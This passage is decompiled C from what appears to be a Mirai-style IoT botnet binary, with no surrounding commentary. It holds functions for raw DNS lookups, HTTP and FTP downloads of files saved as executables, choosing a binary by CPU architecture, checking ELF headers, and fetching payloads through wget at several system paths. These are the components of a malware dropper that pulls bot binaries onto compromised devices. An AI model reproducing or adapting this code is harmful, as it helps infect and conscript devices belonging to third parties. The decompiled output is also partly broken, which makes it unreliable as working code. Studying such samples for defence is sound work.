    (*(code *)PTR_execv_0008ffbc)(*param_1);
    iVar1 = (*(code *)PTR__exit_0008ff20)(0x7f);
    return iVar1;
  }
  if (-1 < iVar1) {
    local_10[0] = 0;
    (*(code *)PTR_waitpid_00090008)(iVar1,local_10,0);
    if ((local_10[0] & 0x7f) == 0) {
      return -(uint)(((int)local_10[0] >> 8 & 0xffU) != 0);
    }
  }
  return -1;
}

// ---- resolv_lookup_fast.part.0 @ 0001cae0 ----

undefined4 resolv_lookup_fast_part_0(uint param_1)

{
  byte bVar1;
  int iVar2;
  int iVar3;
  undefined2 uVar7;
  undefined1 *puVar4;
  byte *pbVar5;
  int iVar6;
  ushort extraout_v1;
  byte *pbVar8;
  byte *pbVar9;
  undefined1 *puVar10;
  int iVar11;
  uint uVar12;
  undefined4 *puVar13;
  undefined4 *puVar14;
  byte local_450 [6];
  ushort local_44a;
  byte local_444 [500];
  undefined2 local_250;
  undefined2 local_24e;
  undefined4 local_24c;
  undefined4 local_248;
  undefined1 local_244 [500];
  undefined2 local_50;
  undefined2 uStack_4e;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30 [2];
  
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,1,0);
  if (-1 < iVar2) {
    local_40 = 0;
    local_3c = 2;
    local_38 = 0;
    local_34 = 0;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x42,&local_40,0x10);
    (*(code *)PTR___time64_0008ff40)(0);
    local_250 = (*(code *)PTR_getpid_0008fed8)();
    local_250 = extraout_v1 ^ local_250;
    local_24e = 0x100;
    local_24c = 0x10000;
    local_248 = 0;
    iVar3 = (*(code *)PTR_strlen_0008ff0c)(param_1);
    puVar10 = local_244;
    uVar12 = param_1 + iVar3;
    for (; param_1 < uVar12; param_1 = param_1 + (uint)(iVar3 != 0) + iVar11) {
      iVar3 = (*(code *)PTR_strchr_00090018)(param_1,0x2e);
      iVar11 = uVar12 - param_1;
      if (iVar3 != 0) {
        iVar11 = iVar3 - param_1;
      }
      if (0x3e < iVar11 - 1U) break;
      *puVar10 = (char)iVar11;
      iVar6 = (*(code *)PTR_memcpy_0008ffd4)(puVar10 + 1,param_1,iVar11);
      puVar10 = (undefined1 *)(iVar6 + iVar11);
    }
    *puVar10 = 0;
    puVar10[1] = 0;
    puVar10[2] = 1;
    puVar10[3] = 0;
    puVar10[4] = 1;
    puVar14 = (undefined4 *)(PTR_PTR_0008ff24 + -0x1f08);
    puVar13 = (undefined4 *)(PTR_PTR_0008ff24 + -0x1ef8);
    do {
      local_4c = 0;
      local_48 = 0;
      local_44 = 0;
      uStack_4e = 0;
      local_50 = 2;
      uVar7 = (*(code *)PTR_htons_0008ff00)(0x35);
      _local_50 = CONCAT22(local_50,uVar7);
      local_4c = (*(code *)PTR_inet_addr_0009000c)(*puVar14);
      puVar4 = (undefined1 *)
               (*(code *)PTR_sendto_00090010)
                         (iVar2,&local_250,puVar10 + (5 - (int)&local_250),0,&local_50,0x10);
      if ((((puVar10 + (5 - (int)&local_250) == puVar4) &&
           (iVar3 = (*(code *)PTR_recv_00090014)(iVar2,local_450,0x200,0), 0xc < iVar3)) &&
          (local_450[0] == local_250._0_1_)) && (local_450[1] == (char)local_250)) {
        pbVar8 = local_444;
        if (local_44a != 0) {
          pbVar5 = local_450 + iVar3;
          for (; pbVar9 = pbVar8, pbVar8 < pbVar5; pbVar8 = pbVar8 + (byte)(bVar1 + 1)) {
            bVar1 = *pbVar8;
            if (bVar1 == 0) {
              pbVar9 = pbVar8 + 5;
              break;
            }
            if ((bVar1 & 0xc0) == 0xc0) {
              pbVar9 = pbVar8 + 2;
              if ((pbVar9 < pbVar5) && (pbVar8[2] == 0)) {
                pbVar9 = pbVar8 + 7;
              }
              break;
            }
          }
          iVar3 = 0;
          do {
            if (pbVar5 < pbVar9 + 10) break;
            pbVar8 = pbVar9 + 2;
            if ((*pbVar9 & 0xc0) != 0xc0) {
              for (; pbVar8 = pbVar9 + 1, pbVar9 < pbVar5; pbVar9 = pbVar9 + *pbVar9 + 1) {
                if (*pbVar9 == 0) {
                  pbVar8 = pbVar9 + 1;
                  break;
                }
              }
            }
            pbVar9 = pbVar8 + 10;
            if (pbVar5 < pbVar9) break;
            if (((*(short *)pbVar8 == 1) && (*(ushort *)(pbVar8 + 8) == 4)) &&
               (pbVar8 + 0xe <= pbVar5)) {
              (*(code *)PTR_memcpy_0008ffd4)(local_30,pbVar9,4);
              (*(code *)PTR_close_0008fecc)(iVar2);
              return local_30[0];
            }
            iVar3 = iVar3 + 1;
            pbVar9 = pbVar9 + *(ushort *)(pbVar8 + 8);
          } while (iVar3 < (int)(uint)local_44a);
        }
      }
      puVar14 = puVar14 + 1;
    } while (puVar14 != puVar13);
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return 0;
}

// ---- ftp_ctrl_line.constprop.0 @ 0001cf14 ----

int ftp_ctrl_line_constprop_0(undefined4 param_1,int param_2)

{
  int iVar1;
  int iVar2;
  char local_28 [12];
  
  iVar2 = 0;
  do {
    iVar1 = (*(code *)PTR_recv_00090014)(param_1,local_28,1,0);
    if ((iVar1 < 1) || (local_28[0] == '\n')) break;
    if (local_28[0] != '\r') {
      *(char *)(param_2 + iVar2) = local_28[0];
      iVar2 = iVar2 + 1;
    }
  } while (iVar2 != 0xff);
  *(undefined1 *)(param_2 + iVar2) = 0;
  return iVar2;
}

// ---- util_strlen @ 0001cfdc ----

void util_strlen(int param_1)

{
  int iVar1;
  
  iVar1 = 0;
  if (param_1 != 0) {
    for (; *(char *)(param_1 + iVar1) != '\0'; iVar1 = iVar1 + 1) {
    }
  }
  return;
}

// ---- util_strcmp @ 0001d008 ----

undefined4 util_strcmp(int param_1,int param_2)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  int iVar4;
  
  iVar1 = util_strlen();
  iVar2 = util_strlen(param_2);
  iVar4 = 0;
  if (iVar1 == iVar2) {
    do {
      pcVar3 = (char *)(param_1 + iVar4);
      if (iVar4 == iVar1) {
        return 1;
      }
      iVar4 = iVar4 + 1;
    } while (*(char *)(param_2 + iVar4 + -1) == *pcVar3);
  }
  return 0;
}

// ---- util_strncmp @ 0001d080 ----

undefined4 util_strncmp(int param_1,int param_2,int param_3)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  
  iVar1 = util_strlen();
  if (param_3 <= iVar1) {
    iVar1 = util_strlen(param_2);
    iVar2 = 0;
    if (param_3 <= iVar1) {
      do {
        pcVar3 = (char *)(param_1 + iVar2);
        if (iVar2 == param_3) {
          return 1;
        }
        iVar2 = iVar2 + 1;
      } while (*(char *)(param_2 + iVar2 + -1) == *pcVar3);
    }
  }
  return 0;
}

// ---- util_memcpy @ 0001d108 ----

void util_memcpy(int param_1,int param_2,int param_3)

{
  int iVar1;
  
  iVar1 = 0;
  if (param_2 != 0) {
    for (; iVar1 != param_3; iVar1 = iVar1 + 1) {
      *(undefined1 *)(param_1 + iVar1) = *(undefined1 *)(param_2 + iVar1);
    }
  }
  return;
}

// ---- util_strcpy @ 0001d138 ----

undefined4 util_strcpy(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  undefined4 uVar1;
  
  uVar1 = util_strlen(param_2,param_2,param_3,param_1);
  util_memcpy(param_1);
  return uVar1;
}

// ---- util_resolve_bin_path.constprop.0 @ 0001d188 ----

int util_resolve_bin_path_constprop_0(char *param_1,int param_2)

{
  int iVar1;
  int iVar2;
  
  if ((param_1 != (char *)0x0) && (*param_1 != '\0')) {
    iVar1 = util_strlen();
    iVar2 = -1;
    if (iVar1 < 0x1f0) {
      util_strcpy(param_2,param_1);
      iVar2 = (*(code *)PTR_access_00090028)(param_2,1);
      if (iVar2 != 0) {
        util_strcpy(param_2 + iVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28fc);
        iVar2 = (*(code *)PTR_access_00090028)(param_2,1);
        if (iVar2 != 0) {
          util_strcpy(param_2 + iVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28f0);
          iVar1 = (*(code *)PTR_access_00090028)(param_2,1);
          return -(uint)(iVar1 != 0);
        }
      }
      iVar2 = 0;
    }
    return iVar2;
  }
  return -1;
}

// ---- util_zero @ 0001d2b4 ----

void util_zero(undefined4 param_1,undefined4 param_2)

{
  (*(code *)PTR_memset_0008fea8)(param_1,0,param_2);
  return;
}

// ---- ftp_connect_ip @ 0001d2d0 ----

int ftp_connect_ip(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  undefined2 local_40;
  undefined2 local_3e;
  undefined4 local_3c;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 *local_20;
  
  iVar1 = (*(code *)PTR_socket_0008fefc)(2,2,0);
  if (-1 < iVar1) {
    util_zero(&local_40,0x10);
    local_40 = 2;
    local_3c = param_1;
    local_3e = (*(code *)PTR_htons_0008ff00)(param_2);
    local_20 = &local_30;
    local_2c = 10;
    local_30 = 0;
    local_24 = 0;
    local_28 = 0;
    (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x42,local_20,0x10);
    (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x43,local_20,0x10);
    iVar2 = (*(code *)PTR_connect_0008ff04)(iVar1,&local_40,0x10);
    if (-1 < iVar2) {
      return iVar1;
    }
    (*(code *)PTR_close_0008fecc)(iVar1);
  }
  return -1;
}

// ---- util_memsearch @ 0001d414 ----

int util_memsearch(int param_1,int param_2,int param_3,int param_4)

{
  int iVar1;
  int iVar2;
  char *pcVar3;
  
  if (param_2 < param_4) {
    return -1;
  }
  iVar1 = 0;
  do {
    iVar2 = 0;
    while( true ) {
      pcVar3 = (char *)(param_1 + iVar1);
      if (param_2 <= iVar1) {
        return -1;
      }
      iVar1 = iVar1 + 1;
      if (*pcVar3 != *(char *)(param_3 + iVar2)) break;
      iVar2 = iVar2 + 1;
      if (param_4 == iVar2) {
        return iVar1;
      }
    }
  } while( true );
}

// ---- util_stristr @ 0001d470 ----

int util_stristr(byte *param_1,int param_2,int param_3)

{
  bool bVar1;
  byte bVar2;
  byte bVar3;
  int iVar4;
  int iVar5;
  byte *pbVar6;
  int iVar7;
  int iVar8;
  
  pbVar6 = param_1;
  iVar4 = util_strlen();
  iVar5 = 0;
  do {
    while( true ) {
      bVar1 = param_2 < 1;
      param_2 = param_2 + -1;
      if (bVar1) {
        return -1;
      }
      bVar2 = *param_1;
      iVar8 = (int)(char)bVar2;
      param_1 = param_1 + 1;
      bVar3 = *(byte *)(param_3 + iVar5);
      iVar7 = (int)(char)bVar3;
      if (bVar2 - 0x41 < 0x1a) {
        iVar8 = (int)((bVar2 + 0x20) * 0x1000000) >> 0x18;
      }
      if (bVar3 - 0x41 < 0x1a) {
        iVar7 = (int)((bVar3 + 0x20) * 0x1000000) >> 0x18;
      }
      if (iVar8 == iVar7) break;
      if (0 < iVar5) {
        param_1 = param_1 + -iVar5;
        param_2 = param_2 + iVar5;
      }
      iVar5 = 0;
    }
    iVar5 = iVar5 + 1;
  } while (iVar4 != iVar5);
  return (int)param_1 - (int)pbVar6;
}

// ---- util_fdgets @ 0001d540 ----

char * util_fdgets(char *param_1,int param_2,undefined4 param_3)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  int iVar4;
  char *pcVar5;
  
  iVar4 = 0;
  pcVar5 = param_1;
  do {
    iVar2 = (*(code *)PTR_read_0008ffb4)(param_3,pcVar5,1);
    pcVar3 = param_1 + iVar4;
    if (iVar2 != 1) goto LAB_0001d5d0;
    iVar4 = iVar4 + 1;
    pcVar3 = param_1 + iVar4;
    if (param_2 + -1 <= iVar4) goto LAB_0001d5d0;
    cVar1 = *pcVar5;
    pcVar5 = pcVar5 + 1;
  } while (cVar1 != '\n');
  pcVar3 = param_1 + iVar4;
LAB_0001d5d0:
  *pcVar3 = '\0';
  if (iVar4 == 0) {
    param_1 = (char *)0x0;
  }
  return param_1;
}

// ---- util_get_binary_name_by_arch @ 0001d604 ----

undefined * util_get_binary_name_by_arch(int param_1)

{
  undefined4 uVar1;
  int iVar2;
  int iVar3;
  
  if (param_1 != 0) {
    uVar1 = util_strlen();
    iVar2 = util_stristr();
    if ((iVar2 == -1) &&
       (iVar3 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2874),
       iVar3 == iVar2)) {
      iVar2 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x286c);
      if ((iVar2 != iVar3) ||
         ((iVar3 = util_stristr(param_1,uVar1,
                                PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2864),
          iVar3 != iVar2 ||
          (iVar2 = util_stristr(param_1,uVar1,
                                PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x285c),
          iVar2 != iVar3)))) {
        return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28d0;
      }
      iVar3 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2858);
      if ((iVar3 != iVar2) ||
         (iVar2 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2850
                              ), iVar2 != iVar3)) {
        return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28dc;
      }
      iVar3 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2848);
      if (iVar3 != iVar2) {
        return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28b8;
      }
      iVar2 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2840);
      if (iVar2 != iVar3) {
        return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28ac;
      }
      iVar2 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x283c);
      if (iVar2 != -1) {
        return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28a0;
      }
      iVar3 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2834);
      if (iVar3 != iVar2) {
        return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2894;
      }
      iVar2 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x282c);
      if ((iVar2 != iVar3) ||
         (iVar3 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2828
                              ), iVar3 != iVar2)) {
        return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28c4;
      }
      iVar2 = util_stristr(param_1,uVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2820);
      if (iVar2 != iVar3) {
        return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2888;
      }
    }
  }
  return PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x28e8;
}

// ---- util_get_binary_arch @ 0001d8c0 ----

void util_get_binary_arch(undefined4 param_1,uint param_2)

{
  int iVar1;
  int iVar2;
  
  iVar2 = param_2 - 1;
  if (4 < param_2) {
    iVar2 = 4;
  }
  iVar1 = (*(code *)PTR_memcpy_0008ffd4)
                    (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2834,iVar2);
  *(undefined1 *)(iVar1 + iVar2) = 0;
  return;
}

// ---- resolv_lookup_fast @ 0001d918 ----

undefined4 resolv_lookup_fast(char *param_1)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 local_10 [2];
  
  if (param_1 == (char *)0x0) {
    return 0;
  }
  uVar2 = 0;
  if ((*param_1 != '\0') &&
     (iVar1 = (*(code *)PTR_inet_aton_00090034)(param_1,local_10), uVar2 = local_10[0], iVar1 == 0))
  {
    uVar2 = resolv_lookup_fast_part_0(param_1);
  }
  return uVar2;
}

// ---- util_http_download_file @ 0001d9a0 ----

int util_http_download_file(undefined4 param_1,uint param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  undefined1 *puVar7;
  undefined *puVar8;
  int iVar9;
  undefined1 auStack_1238 [4];
  undefined1 auStack_1234 [4092];
  undefined1 auStack_238 [512];
  undefined2 local_38;
  undefined2 local_36;
  int local_34;
  
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,2,0);
  if (-1 < iVar2) {
    util_zero(&local_38,0x10);
    local_38 = 2;
    local_36 = (*(code *)PTR_htons_0008ff00)(param_2 & 0xffff);
    iVar3 = (*(code *)PTR_inet_addr_0009000c)(param_1);
    if (((iVar3 != -1) || (iVar3 = resolv_lookup_fast(param_1), iVar3 != 0)) &&
       (local_34 = iVar3, iVar3 = (*(code *)PTR_connect_0008ff04)(iVar2,&local_38,0x10), -1 < iVar3)
       ) {
      uVar4 = (*(code *)PTR_snprintf_0008feec)
                        (auStack_238,0x200,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x281c,
                         param_3,param_1,param_2);
      (*(code *)PTR_send_00090038)(iVar2,auStack_238,uVar4,0);
      iVar3 = (*(code *)PTR_open_0008fec4)(param_4,0x301,0x1ed);
      iVar9 = 0;
      bVar1 = false;
      if (-1 < iVar3) {
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x264c;
LAB_0001db38:
        iVar5 = (*(code *)PTR_recv_00090014)(iVar2,auStack_1238,0x1000,0);
        if (iVar5 < 1) {
          (*(code *)PTR_close_0008fecc)(iVar3);
          (*(code *)PTR_close_0008fecc)(iVar2);
          if (!bVar1) {
            return -1;
          }
          if (iVar9 == 0) {
            return -1;
          }
          return iVar9;
        }
        puVar7 = auStack_1238;
        if (!bVar1) goto code_r0x0001db64;
        goto LAB_0001db98;
      }
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return -1;
code_r0x0001db64:
  iVar6 = util_memsearch(auStack_1238,iVar5,puVar8,4);
  if (iVar6 != -1) {
    iVar5 = iVar5 - (iVar6 + 4);
    bVar1 = true;
    if (0 < iVar5) {
      puVar7 = auStack_1238 + iVar6 + 4;
LAB_0001db98:
      (*(code *)PTR_write_0008ffc4)(iVar3,puVar7,iVar5);
      iVar9 = iVar9 + iVar5;
    }
  }
  goto LAB_0001db38;
}

// ---- util_ftp_download_file @ 0001dc2c ----

int util_ftp_download_file(undefined4 param_1,uint param_2,char *param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  undefined4 uVar7;
  int iVar8;
  code *pcVar9;
  undefined1 auStack_1268 [4];
  undefined1 auStack_1264 [4];
  undefined1 auStack_1260 [4];
  undefined1 auStack_125c [4];
  int local_1258;
  uint local_1254 [1019];
  undefined1 auStack_268 [4];
  uint local_264;
  undefined1 auStack_168 [256];
  uint local_68 [4];
  undefined2 local_58;
  undefined2 local_56;
  int local_54;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  code *local_30;
  undefined4 *local_2c;
  
  if ((param_3 == (char *)0x0) || (*param_3 == '\0')) {
    return -1;
  }
  util_strlen(param_3);
  iVar1 = util_memsearch();
  if (iVar1 != -1) {
    return -1;
  }
  iVar1 = (*(code *)PTR_strchr_00090018)();
  if (iVar1 != 0) {
    return -1;
  }
  iVar1 = (*(code *)PTR_strchr_00090018)(param_3,0x5c);
  if (iVar1 != 0) {
    return -1;
  }
  iVar1 = (*(code *)PTR_socket_0008fefc)(2,2,0);
  if (iVar1 < 0) {
    return -1;
  }
  pcVar9 = (code *)PTR_util_zero_0009002c;
  util_zero(&local_58,0x10);
  local_58 = 2;
  local_56 = (*(code *)PTR_htons_0008ff00)(param_2 & 0xffff);
  iVar2 = (*(code *)PTR_inet_addr_0009000c)(param_1);
  local_30 = pcVar9;
  if ((iVar2 == -1) && (iVar2 = resolv_lookup_fast(param_1), iVar2 == 0)) goto LAB_0001ddcc;
  local_2c = &local_48;
  local_44 = 0xf;
  local_48 = 0;
  local_3c = 0;
  local_40 = 0;
  local_54 = iVar2;
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x42,local_2c,0x10);
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x43,local_2c,0x10);
  iVar3 = (*(code *)PTR_connect_0008ff04)(iVar1,&local_58,0x10);
  if ((iVar3 < 0) ||
     ((iVar3 = ftp_ctrl_line_constprop_0(iVar1,auStack_168), iVar3 < 1 ||
      (iVar3 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x27c8,3),
      iVar3 == 0)))) goto LAB_0001ddcc;
  (*(code *)PTR_send_00090038)(iVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x27c4,0xb,0);
  iVar3 = ftp_ctrl_line_constprop_0(iVar1,auStack_168);
  if ((iVar3 < 1) ||
     ((iVar3 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x27b8,3),
      iVar3 == 0 &&
      (iVar3 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x27b4),
      iVar3 == 0)))) goto LAB_0001ddcc;
  (*(code *)PTR_send_00090038)(iVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x27b0,0xe,0);
  iVar3 = ftp_ctrl_line_constprop_0(iVar1,auStack_168);
  if ((iVar3 < 1) ||
     (iVar3 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x27b4,3),
     iVar3 == 0)) goto LAB_0001ddcc;
  (*(code *)PTR_send_00090038)(iVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x27a0,8,0);
  iVar3 = ftp_ctrl_line_constprop_0(iVar1,auStack_168);
  if (iVar3 < 1) goto LAB_0001ddcc;
  local_2c = (undefined4 *)PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
  iVar3 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3440,3);
  if ((iVar3 == 0) &&
     (iVar3 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2794),
     iVar3 == 0)) goto LAB_0001ddcc;
  (*(code *)PTR_send_00090038)(iVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2790,6,0);
  iVar3 = ftp_ctrl_line_constprop_0(iVar1,auStack_168);
  if ((iVar3 < 1) ||
     (((iVar3 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2788,3),
       iVar3 == 0 ||
       (iVar3 = (*(code *)PTR_strstr_0008ff98)
                          (auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2784),
       iVar3 == 0)) || (uVar4 = (*(code *)PTR_atol_00090044)(iVar3 + 4), 0xfffe < uVar4 - 1)))) {
    (*(code *)PTR_send_00090038)(iVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x277c,6,0);
    iVar3 = ftp_ctrl_line_constprop_0(iVar1,auStack_168);
    if ((((0 < iVar3) &&
         (iVar3 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2774,3
                              ), iVar3 != 0)) &&
        (iVar3 = (*(code *)PTR_strchr_00090018)(auStack_168,0x28), iVar3 != 0)) &&
       ((iVar3 = (*(code *)PTR_sscanf_0008ff4c)
                           (iVar3,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2770,
                            auStack_1268,auStack_1264,auStack_1260,auStack_125c,&local_1258,
                            local_1254), iVar3 == 6 &&
        (uVar4 = local_1258 << 8 | local_1254[0], uVar4 - 1 < 0xffff)))) goto LAB_0001e180;
    uVar4 = 0xffffffff;
LAB_0001e1a4:
    uVar5 = (*(code *)PTR_socket_0008fefc)(2,2,0);
    if ((int)uVar5 < 0) goto LAB_0001ddcc;
    (*local_30)(local_68,0x10);
    local_68[0] = 0x20000;
    local_68[1] = 0;
    iVar2 = (*(code *)PTR_bind_00090048)(uVar5,local_68,0x10);
    if ((-1 < iVar2) && (iVar2 = (*(code *)PTR_listen_0009004c)(uVar5,1), -1 < iVar2)) {
      local_34 = 0x10;
      (*(code *)PTR_getsockname_00090050)(uVar5,local_68,&local_34);
      uVar6 = (*(code *)PTR_ntohs_00090054)(local_68[0] & 0xffff);
      local_38 = 0x10;
      (*(code *)PTR_getsockname_00090050)(iVar1,auStack_268,&local_38);
      uVar7 = (*(code *)PTR_snprintf_0008feec)
                        (auStack_1268,0x40,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x275c,
                         local_264 >> 0x18,local_264 >> 0x10 & 0xff,local_264 >> 8 & 0xff,
                         local_264 & 0xff,(int)uVar6 >> 8,uVar6 & 0xff);
      (*(code *)PTR_send_00090038)(iVar1,auStack_1268,uVar7,0);
      iVar2 = ftp_ctrl_line_constprop_0(iVar1,auStack_168);
      if ((0 < iVar2) &&
         (iVar2 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3440,3)
         , iVar2 != 0)) goto LAB_0001e350;
    }
  }
  else {
LAB_0001e180:
    uVar4 = ftp_connect_ip(iVar2,uVar4 & 0xffff);
    uVar5 = 0xffffffff;
    if ((int)uVar4 < 0) goto LAB_0001e1a4;
LAB_0001e350:
    uVar7 = (*(code *)PTR_snprintf_0008feec)
                      (auStack_268,0x100,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2740,
                       param_3);
    (*(code *)PTR_send_00090038)(iVar1,auStack_268,uVar7,0);
    iVar2 = ftp_ctrl_line_constprop_0(iVar1,auStack_168);
    if ((iVar2 < 1) ||
       (iVar2 = util_strncmp(auStack_168,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2734,3),
       iVar2 == 0)) {
      if (-1 < (int)uVar4) {
        (*(code *)PTR_close_0008fecc)(uVar4);
      }
      if (uVar5 == 0xffffffff) goto LAB_0001ddcc;
    }
    else {
      if (uVar5 != 0xffffffff) {
        local_68[1] = 10;
        local_68[0] = 0;
        local_68[3] = 0;
        local_68[2] = 0;
        iVar2 = (*(code *)PTR_memset_0008fea8)(auStack_1268,0,0x80);
        *(int *)(iVar2 + (uVar5 >> 5) * 4) = 1 << (uVar5 & 0x1f);
        iVar2 = (*(code *)PTR___select_time64_00090058)(uVar5 + 1,iVar2,0,0,local_68);
        if (iVar2 < 1) goto LAB_0001e20c;
        uVar4 = (*(code *)PTR_accept_0009005c)(uVar5,0,0);
        (*(code *)PTR_close_0008fecc)(uVar5);
        if ((int)uVar4 < 0) goto LAB_0001ddcc;
      }
      uVar5 = uVar4;
      iVar2 = (*(code *)PTR_open_0008fec4)(param_4,0x301,0x1ed);
      if (-1 < iVar2) {
        iVar3 = 0;
        while (iVar8 = (*(code *)PTR_recv_00090014)(uVar5,auStack_1268,0x1000,0), 0 < iVar8) {
          (*(code *)PTR_write_0008ffc4)(iVar2,auStack_1268,iVar8);
          iVar3 = iVar3 + iVar8;
        }
        (*(code *)PTR_close_0008fecc)(iVar2);
        (*(code *)PTR_close_0008fecc)(uVar5);
        ftp_ctrl_line_constprop_0(iVar1,auStack_168);
        (*(code *)PTR_send_00090038)
                  (iVar1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2730,6,0);
        (*(code *)PTR_close_0008fecc)(iVar1);
        if (iVar3 == 0) {
          return -1;
        }
        return iVar3;
      }
    }
  }
LAB_0001e20c:
  (*(code *)PTR_close_0008fecc)(uVar5);
LAB_0001ddcc:
  (*(code *)PTR_close_0008fecc)(iVar1);
  return -1;
}

// ---- util_verify_elf_magic @ 0001e5ac ----

bool util_verify_elf_magic(undefined4 param_1)

{
  int iVar1;
  undefined4 local_18;
  int local_10;
  
  local_10 = (*(code *)PTR_open_0008fec4)(param_1,0);
  if (-1 < local_10) {
    local_18 = 0;
    iVar1 = (*(code *)PTR_read_0008ffb4)(local_10,&local_18,4);
    (*(code *)PTR_close_0008fecc)(local_10);
    if (iVar1 != 4) {
      return false;
    }
    if (local_18._0_1_ != '\x7f') {
      return false;
    }
    if (local_18._1_1_ != 'E') {
      return false;
    }
    if (local_18._2_1_ == 'L') {
      return (char)local_18 == 'F';
    }
  }
  return false;
}

// ---- util_download_bin_with_tools.part.0 @ 0001e674 ----

undefined4 util_download_bin_with_tools_part_0(undefined4 param_1,undefined *param_2)

{
  undefined *puVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  undefined *puVar5;
  undefined *puVar6;
  undefined1 auStack_360 [512];
  undefined1 auStack_160 [256];
  undefined1 *local_60;
  undefined *local_5c;
  undefined *local_58;
  undefined *local_54;
  undefined *local_50;
  undefined *local_4c;
  undefined1 *local_48;
  undefined *local_44;
  undefined4 local_40;
  int local_3c [5];
  
  local_3c[0] = *(int *)PTR_s_usr_bin_wget_00090060;
  local_3c[1] = *(undefined4 *)PTR_s_bin_wget_00090064;
  piVar3 = local_3c;
  local_3c[2] = *(undefined4 *)PTR_s_usr_local_bin_wget_00090068;
  local_3c[3] = 0;
  puVar5 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2708;
  puVar6 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2704;
  piVar4 = piVar3;
  while( true ) {
    puVar1 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
    if (*piVar4 == 0) break;
